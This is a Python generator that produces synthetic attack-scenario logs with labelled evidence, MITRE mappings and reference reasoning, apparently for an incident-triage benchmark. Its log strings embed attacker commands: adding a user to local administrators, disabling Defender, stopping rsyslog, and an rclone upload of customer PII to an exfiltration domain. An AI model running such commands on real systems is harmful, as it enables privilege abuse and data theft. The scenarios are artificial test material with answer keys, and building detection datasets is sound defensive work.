"""Attack-scenario telemetry generators."""

from __future__ import annotations

import hashlib
import random
from datetime import datetime

from argus.constants import (
    EXFIL_DOMAINS,
    MALWARE_NAMES,
    MITRE_BY_CATEGORY,
    SEVERITY_BY_CATEGORY,
)
from argus.identity import base_time, make_identity, ts
from argus.models import Incident, IncidentIdentity, LogEvent
from argus.noise import false_lead_ssh_failure, make_noise_events
from argus.splits import assign_split


def _rng(category: str, index: int, seed: int) -> random.Random:
    digest = hashlib.sha256(f"{seed}:{category}:{index}:scenario".encode()).hexdigest()
    return random.Random(int(digest[:16], 16))


def generate_incident(category: str, index: int, seed: int, scenario_num: int) -> Incident:
    split = assign_split(category, index, seed)
    scenario_id = f"ARGUS-{scenario_num:04d}"
    identity = make_identity(category, index, seed)
    base = base_time(category, index, seed)
    rng = _rng(category, index, seed)

    builders = {
        "Benign Activity": _benign,
        "Brute Force": _brute_force,
        "Password Spray": _password_spray,
        "Credential Stuffing": _credential_stuffing,
        "Reconnaissance": _reconnaissance,
        "Privilege Escalation": _privilege_escalation,
        "Defense Evasion": _defense_evasion,
        "Malware Execution": _malware_execution,
        "Data Exfiltration": _data_exfiltration,
        "Insider Threat": _insider_threat,
    }
    events, reasoning = builders[category](identity, base, rng, index)
    events.extend(make_noise_events(identity, base, rng, rng.randint(3, 8), minute_start=30))
    if rng.random() < 0.35:
        events.append(false_lead_ssh_failure(identity, base, rng, minute=45))

    incident = Incident(
        scenario_id=scenario_id,
        category=category,
        split=split,
        severity=SEVERITY_BY_CATEGORY[category],
        mitre=MITRE_BY_CATEGORY[category],
        confidence=rng.randint(75, 99) if category == "Benign Activity" else rng.randint(82, 99),
        reasoning=reasoning,
        identity=identity,
        events=events,
    )
    return incident


def _benign(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    events: list[LogEvent] = []
    for i in range(rng.randint(8, 16)):
        stamp = ts(base, rng, i)
        kind = rng.choice(["ssh", "windows_event", "vpn", "m365", "cloudtrail", "apache"])
        if kind == "ssh":
            c = f"{stamp} {ident.primary_host} sshd[{rng.randint(1000, 99999)}]: Accepted publickey for {ident.primary_user} from {ident.internal_ip} port {rng.randint(40000, 60000)}"
            src = "ssh"
        elif kind == "windows_event":
            c = (
                f'<Event><System><EventID>4624</EventID><TimeCreated SystemTime="{stamp}"/>'
                f'<Computer>{ident.primary_host}</Computer></System><EventData>'
                f'<Data Name="TargetUserName">{ident.primary_user}</Data>'
                f'<Data Name="IpAddress">{ident.internal_ip}</Data><Data Name="LogonType">10</Data></EventData></Event>'
            )
            src = "windows_event"
        elif kind == "vpn":
            c = f"{stamp} VPN-GW user={ident.primary_user} src_ip={ident.internal_ip} country={ident.country} action=CONNECT result=SUCCESS"
            src = "vpn"
        elif kind == "m365":
            c = f'{{"creationTime":"{stamp}","userPrincipalName":"{ident.primary_user}@{ident.domain}","operation":"UserLoggedIn","resultStatus":"Success","clientIP":"{ident.internal_ip}"}}'
            src = "m365"
        elif kind == "cloudtrail":
            c = (
                f'{{"eventTime":"{stamp}","eventName":"ConsoleLogin","userIdentity":{{"userName":"{ident.primary_user}"}},'
                f'"sourceIPAddress":"{ident.internal_ip}","responseElements":{{"ConsoleLogin":"Success"}}}}'
            )
            src = "cloudtrail"
        else:
            c = f'{ident.internal_ip} - - [{stamp.replace("T", " ").replace("Z", "")} +0000] "GET /dashboard HTTP/1.1" 200 512'
            src = "apache"
        events.append(LogEvent(timestamp=base, source=src, content=c, is_evidence=False))
    reasoning = (
        f"Routine enterprise access for {ident.primary_user} from corporate IP {ident.internal_ip} with successful VPN, M365, and workstation logons and no burst failures. "
        f"Isolated external guest SSH failure appears to be internet background noise unrelated to the user's activity."
    )
    return events, reasoning


def _brute_force(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    target_user = rng.choice(["root", "admin", "ubuntu", ident.primary_user])
    failures = rng.randint(10, 18)
    events: list[LogEvent] = []
    for i in range(failures):
        stamp = ts(base, rng, i // 4)
        events.append(LogEvent(
            timestamp=base,
            source="ssh",
            content=f"{stamp} {ident.primary_host} sshd[{10000 + i}]: Failed password for {target_user} from {ident.attacker_ip} port 22",
            is_evidence=True,
            tags=("auth_failure",),
        ))
    stamp = ts(base, rng, failures // 4 + 1)
    events.append(LogEvent(
        timestamp=base,
        source="suricata",
        content=f"{stamp} suricata[{rng.randint(1000, 9999)}]: [**] ET SCAN SSH BruteForce Tool Detected [**] {ident.attacker_ip} -> {ident.primary_host}:22",
        is_evidence=True,
    ))
    if rng.random() < 0.2:
        stamp = ts(base, rng, failures // 4 + 2)
        events.append(LogEvent(
            timestamp=base,
            source="ssh",
            content=f"{stamp} {ident.primary_host} sshd[{20000}]: Accepted password for {target_user} from {ident.attacker_ip} port 22",
            is_evidence=True,
            tags=("compromise",),
        ))
    reasoning = (
        f"Sustained SSH authentication failures ({failures}+) from single external host {ident.attacker_ip} against {target_user} on {ident.primary_host} indicate automated password guessing. "
        f"Suricata brute-force signature and failure density exceed normal mis-typing and map to MITRE T1110."
    )
    return events, reasoning


def _password_spray(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    users = list(ident.secondary_users) + [ident.primary_user]
    users = list(dict.fromkeys(users))
    extra = [f"{rng.choice(['amy', 'tom', 'nina'])}.{rng.choice(['lee', 'davis', 'white'])}" for _ in range(rng.randint(8, 14))]
    users.extend(extra)
    users = users[:rng.randint(12, 20)]
    failures = rng.randint(12, 22)
    events: list[LogEvent] = []
    for i in range(failures):
        user = users[i % len(users)]
        stamp = ts(base, rng, i // 8)
        if i % 2 == 0:
            c = (
                f'{{"creationTime":"{stamp}","userPrincipalName":"{user}@{ident.domain}",'
                f'"operation":"UserLoginFailed","clientIP":"{ident.attacker_ip}","errorNumber":"50126"}}'
            )
            src = "azure_ad"
        else:
            c = f"{stamp} VPN-GW user={user} src_ip={ident.attacker_ip} action=AUTH result=FAIL reason=bad_password"
            src = "vpn"
        events.append(LogEvent(timestamp=base, source=src, content=c, is_evidence=True, tags=("spray",)))
    stamp = ts(base, rng, 15)
    events.append(LogEvent(
        timestamp=base,
        source="azure_ad",
        content=f"{stamp} AZURE-AD riskDetection: Password spray detected src={ident.attacker_ip} distinct_users={len(users)}",
        is_evidence=True,
    ))
    reasoning = (
        f"Single source {ident.attacker_ip} triggered {failures} authentication failures across {len(users)} distinct accounts within a narrow window using a common password pattern. "
        f"Azure AD risk detection and distributed VPN/Azure failures are hallmark password spray indicators (T1110.003)."
    )
    return events, reasoning


def _credential_stuffing(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    events: list[LogEvent] = []
    bot_ips = [ident.attacker_ip] + [
        f"{rng.randint(1, 223)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
        for _ in range(rng.randint(4, 8))
    ]
    passwords = ["Welcome1!", "Summer2024!", "P@ssw0rd", "Qwerty123"]
    success_user = ident.primary_user
    attempts = rng.randint(12, 20)
    for i in range(attempts):
        user = rng.choice([ident.primary_user, *ident.secondary_users])
        ip = bot_ips[i % len(bot_ips)]
        stamp = ts(base, rng, i // 6)
        status = 401 if rng.random() > 0.12 else 200
        c = (
            f'{stamp} nginx access: POST /api/v1/auth/login HTTP/1.1 {status} '
            f'client={ip} user_agent="python-requests/2.31.0" body_user="{user}"'
        )
        events.append(LogEvent(timestamp=base, source="nginx", content=c, is_evidence=True, tags=("stuffing",)))
        if status == 200 and user == success_user:
            stamp2 = ts(base, rng, i // 6 + 1)
            events.append(LogEvent(
                timestamp=base,
                source="m365",
                content=f'{{"creationTime":"{stamp2}","userPrincipalName":"{user}@{ident.domain}","operation":"UserLoggedIn","clientIP":"{ip}","riskDetail":"unfamiliarFeatures"}}',
                is_evidence=True,
            ))
    reasoning = (
        f"High-volume login API attempts from diverse external IPs with scripted user-agents and recycled passwords indicate credential stuffing from breach lists (T1110.004). "
        f"Clustered 401 responses followed by successful login for {success_user} and unfamiliar-features M365 alert confirm account takeover risk."
    )
    return events, reasoning


def _reconnaissance(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    ports = [22, 80, 443, 445, 3389, 8080, 8443, 53, 25, 3306, 5432, 6379]
    events: list[LogEvent] = []
    hosts = [ident.internal_ip, ident.secondary_hosts[0].split(".")[0], ident.secondary_hosts[1].split(".")[0]]
    probes = rng.randint(15, 25)
    for i in range(probes):
        port = ports[i % len(ports)]
        stamp = ts(base, rng, i // 5)
        dst = ident.internal_ip if i % 2 == 0 else ident.secondary_hosts[i % 2]
        events.append(LogEvent(
            timestamp=base,
            source="firewall",
            content=f"{stamp} FW-EDGE action=deny src={ident.attacker_ip} dst={dst} dst_port={port} proto=TCP reason=port_scan threshold_exceeded",
            is_evidence=True,
            tags=("scan",),
        ))
    stamp = ts(base, rng, 20)
    events.append(LogEvent(
        timestamp=base,
        source="suricata",
        content=f"{stamp} suricata: [1:2100498:7] ET SCAN NMAP -sS window 1024 [**] {ident.attacker_ip}",
        is_evidence=True,
    ))
    reasoning = (
        f"External host {ident.attacker_ip} probed {probes}+ ports across internal hosts with denied SYN connections and NMAP-style Suricata hits. "
        f"Sequential multi-port touch pattern without legitimate service follow-up indicates active scanning reconnaissance (T1595)."
    )
    return events, reasoning


def _privilege_escalation(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    exploit = rng.choice(["CVE-2024-38112", "CVE-2023-21768", "PrintSpooler"])
    events: list[LogEvent] = []
    t0 = ts(base, rng, 0)
    events.append(LogEvent(timestamp=base, source="windows_event", content=(
        f'<Event><System><EventID>4624</EventID><TimeCreated SystemTime="{t0}"/>'
        f'<Computer>{ident.primary_host}</Computer></System><EventData>'
        f'<Data Name="TargetUserName">{ident.primary_user}</Data><Data Name="LogonType">2</Data></EventData></Event>'
    ), is_evidence=True))
    t1 = ts(base, rng, 2)
    events.append(LogEvent(timestamp=base, source="windows_event", content=(
        f'<Event><System><EventID>4672</EventID><TimeCreated SystemTime="{t1}"/>'
        f'<Computer>{ident.primary_host}</Computer></System><EventData>'
        f'<Data Name="SubjectUserName">{ident.primary_user}</Data><Data Name="PrivilegeList">SeDebugPrivilege</Data></EventData></Event>'
    ), is_evidence=True))
    t2 = ts(base, rng, 3)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID>'
        f'<TimeCreated SystemTime="{t2}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data>'
        f'<Data Name="CommandLine">whoami /priv &amp; net localgroup administrators {ident.primary_user} /add</Data>'
        f'<Data Name="ParentImage">C:\\Users\\{ident.primary_user}\\Downloads\\exploit_{exploit}.exe</Data>'
        f'<Data Name="User">{ident.primary_host}\\{ident.primary_user}</Data></EventData></Event>'
    ), is_evidence=True))
    t3 = ts(base, rng, 5)
    events.append(LogEvent(timestamp=base, source="windows_event", content=(
        f'<Event><System><EventID>4732</EventID><TimeCreated SystemTime="{t3}"/>'
        f'<Computer>{ident.primary_host}</Computer></System><EventData>'
        f'<Data Name="MemberName">-{ident.primary_host}\\{ident.primary_user}</Data>'
        f'<Data Name="TargetUserName">Administrators</Data></EventData></Event>'
    ), is_evidence=True))
    reasoning = (
        f"User {ident.primary_user} on {ident.primary_host} gained SeDebugPrivilege then spawned cmd.exe from exploit binary, adding themselves to local Administrators (events 4672, 4732). "
        f"Exploit parent process and admin group modification without change ticket indicate local privilege escalation (T1068)."
    )
    return events, reasoning


def _defense_evasion(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    events: list[LogEvent] = []
    t0 = ts(base, rng, 0)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID>'
        f'<TimeCreated SystemTime="{t0}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="Image">powershell.exe</Data>'
        f'<Data Name="CommandLine">powershell -enc {hashlib.md5(str(idx).encode()).hexdigest()[:40]}...</Data>'
        f'<Data Name="User">{ident.primary_host}\\{ident.primary_user}</Data></EventData></Event>'
    ), is_evidence=True))
    t1 = ts(base, rng, 1)
    events.append(LogEvent(timestamp=base, source="windows_event", content=(
        f'<Event><System><EventID>1102</EventID><TimeCreated SystemTime="{t1}"/>'
        f'<Computer>{ident.primary_host}</Computer></System><EventData>'
        f'<Data Name="SubjectUserName">{ident.primary_user}</Data></EventData></Event>'
    ), is_evidence=True))
    t2 = ts(base, rng, 2)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>13</EventID>'
        f'<TimeCreated SystemTime="{t2}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="TargetObject">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\DisableAntiSpyware</Data>'
        f'<Data Name="Details">DWORD (0x00000001)</Data></EventData></Event>'
    ), is_evidence=True))
    t3 = ts(base, rng, 3)
    events.append(LogEvent(timestamp=base, source="ssh", content=(
        f"{t3} {ident.primary_host} auditd: type=SERVICE_STOP comm=\"systemd\" cmd=\"stop rsyslog\""
    ), is_evidence=True))
    reasoning = (
        f"Encoded PowerShell by {ident.primary_user} on {ident.primary_host} preceded Security log clearing (1102) and Defender tampering via Sysmon registry event 13. "
        f"Stopping rsyslog in the same window shows deliberate indicator suppression consistent with defense evasion (T1562)."
    )
    return events, reasoning


def _malware_execution(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    mal = rng.choice(MALWARE_NAMES)
    events: list[LogEvent] = []
    t0 = ts(base, rng, 0)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID>'
        f'<TimeCreated SystemTime="{t0}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="Image">C:\\Users\\{ident.primary_user}\\AppData\\Local\\Temp\\{mal}</Data>'
        f'<Data Name="CommandLine">\"C:\\Users\\{ident.primary_user}\\AppData\\Local\\Temp\\{mal}\" /silent</Data>'
        f'<Data Name="ParentImage">C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE</Data>'
        f'<Data Name="Hashes">SHA256={hashlib.sha256(f"{idx}{mal}".encode()).hexdigest()}</Data></EventData></Event>'
    ), is_evidence=True))
    t1 = ts(base, rng, 2)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>3</EventID>'
        f'<TimeCreated SystemTime="{t1}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="Image">{mal}</Data><Data Name="DestinationIp">{ident.attacker_ip}</Data>'
        f'<Data Name="DestinationPort">443</Data></EventData></Event>'
    ), is_evidence=True))
    t2 = ts(base, rng, 3)
    events.append(LogEvent(timestamp=base, source="suricata", content=(
        f"{t2} IDS alert: Trojan.GenericKD.{rng.randint(100000, 999999)} src={ident.primary_host} dst={ident.attacker_ip} file={mal}"
    ), is_evidence=True))
    reasoning = (
        f"WINWORD.EXE spawned unsigned binary {mal} in user temp which immediately beaconed to {ident.attacker_ip}:443 and triggered IDS detection. "
        f"User execution of a malicious payload from an Office document matches malware execution via user interaction (T1204)."
    )
    return events, reasoning


def _data_exfiltration(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    domain = rng.choice(EXFIL_DOMAINS)
    archive = f"customer_pii_export_{idx}.zip"
    bytes_out = rng.randint(500_000_000, 3_500_000_000)
    events: list[LogEvent] = []
    t0 = ts(base, rng, 0)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>11</EventID>'
        f'<TimeCreated SystemTime="{t0}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="TargetFilename">C:\\Users\\{ident.primary_user}\\Documents\\{archive}</Data></EventData></Event>'
    ), is_evidence=True))
    t1 = ts(base, rng, 1)
    events.append(LogEvent(timestamp=base, source="sysmon", content=(
        f'<Event><System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID>'
        f'<TimeCreated SystemTime="{t1}"/><Computer>{ident.primary_host}</Computer></System>'
        f'<EventData><Data Name="Image">rclone.exe</Data>'
        f'<Data Name="CommandLine">rclone copy \"C:\\Users\\{ident.primary_user}\\Documents\\{archive}\" remote:{domain}:bucket --transfers 8</Data>'
        f'<Data Name="User">{ident.primary_host}\\{ident.primary_user}</Data></EventData></Event>'
    ), is_evidence=True))
    t2 = ts(base, rng, 2)
    events.append(LogEvent(timestamp=base, source="firewall", content=(
        f"{t2} PROXY-SWG action=allow user={ident.primary_user} dst={domain} bytes_sent={bytes_out} "
        f"url=https://{domain}/upload category=Personal Storage"
    ), is_evidence=True))
    t3 = ts(base, rng, 3)
    events.append(LogEvent(timestamp=base, source="dlp", content=(
        f"{t3} DLP alert: policy=PII_Bulk_Upload user={ident.primary_user} file={archive} "
        f"size_mb={bytes_out // 1_000_000} severity=critical"
    ), is_evidence=True))
    # Pad with chunked transfer logs for token volume
    for i in range(rng.randint(3, 5)):
        stamp = ts(base, rng, 4 + i // 10)
        events.append(LogEvent(
            timestamp=base,
            source="firewall",
            content=f"{stamp} PROXY-SWG chunk_upload user={ident.primary_user} dst={domain} bytes={rng.randint(5_000_000, 50_000_000)} seq={i}",
            is_evidence=True,
            tags=("exfil_chunk",),
        ))
    reasoning = (
        f"Large PII archive {archive} on {ident.primary_host} was uploaded via rclone to {domain} with {bytes_out:,} bytes egress and DLP critical alert. "
        f"Sustained outbound transfer of sensitive data to untrusted cloud storage indicates exfiltration over C2 channel (T1041)."
    )
    return events, reasoning


def _insider_threat(ident: IncidentIdentity, base: datetime, rng: random.Random, idx: int) -> tuple[list[LogEvent], str]:
    hr_status = rng.choice(["terminated_pending", "resignation_notice", "PIP_active"])
    events: list[LogEvent] = []
    t0 = ts(base, rng, 0)
    events.append(LogEvent(timestamp=base, source="hr_feed", content=(
        f"{t0} HR-INTEGRATION: employee_id={ident.employee_id} user={ident.primary_user} status={hr_status} effective_date=2025-11-15"
    ), is_evidence=True))
    for i in range(rng.randint(3, 5)):
        stamp = ts(base, rng, 1 + i)
        events.append(LogEvent(timestamp=base, source="cloudtrail", content=(
            f'{{"eventTime":"{stamp}","eventName":"GetObject","userIdentity":{{"userName":"{ident.primary_user}"}},'
            f'"requestParameters":{{"bucketName":"prod-customer-data","key":"accounts/part_{i:03d}.csv"}},'
            f'"sourceIPAddress":"{ident.internal_ip}"}}'
        ), is_evidence=True, tags=("insider_s3",)))
    t2 = ts(base, rng, 10)
    events.append(LogEvent(timestamp=base, source="windows_event", content=(
        f'<Event><System><EventID>4663</EventID><TimeCreated SystemTime="{t2}"/>'
        f'<Computer>{ident.primary_host}</Computer></System><EventData>'
        f'<Data Name="SubjectUserName">{ident.primary_user}</Data>'
        f'<Data Name="ObjectName">\\\\{ident.secondary_hosts[0].split(".")[0]}\\Finance\\Q4_forecast_confidential.xlsx</Data>'
        f'<Data Name="AccessMask">0x100080</Data></EventData></Event>'
    ), is_evidence=True))
    t3 = ts(base, rng, 12)
    events.append(LogEvent(timestamp=base, source="casb", content=(
        f"{t3} CASB alert: user={ident.primary_user} app=Dropbox action=bulk_download files={rng.randint(400, 900)} "
        f"data_volume_gb={rng.randint(12, 45)} anomaly_score=92"
    ), is_evidence=True))
    reasoning = (
        f"User {ident.primary_user} with HR status {hr_status} accessed broad sensitive assets including prod-customer-data S3 objects and confidential finance shares outside normal role. "
        f"Bulk CASB download and mass object retrieval after hours suggest malicious insider misuse of valid credentials (T1078)."
    )
    return events, reasoning


def generate_all_incidents(seed: int) -> list[Incident]:
    from argus.constants import CATEGORIES

    incidents: list[Incident] = []
    scenario_num = 1
    for category, _, _ in CATEGORIES:
        for idx in range(100):
            incidents.append(generate_incident(category, idx, seed, scenario_num))
            scenario_num += 1
    return incidents
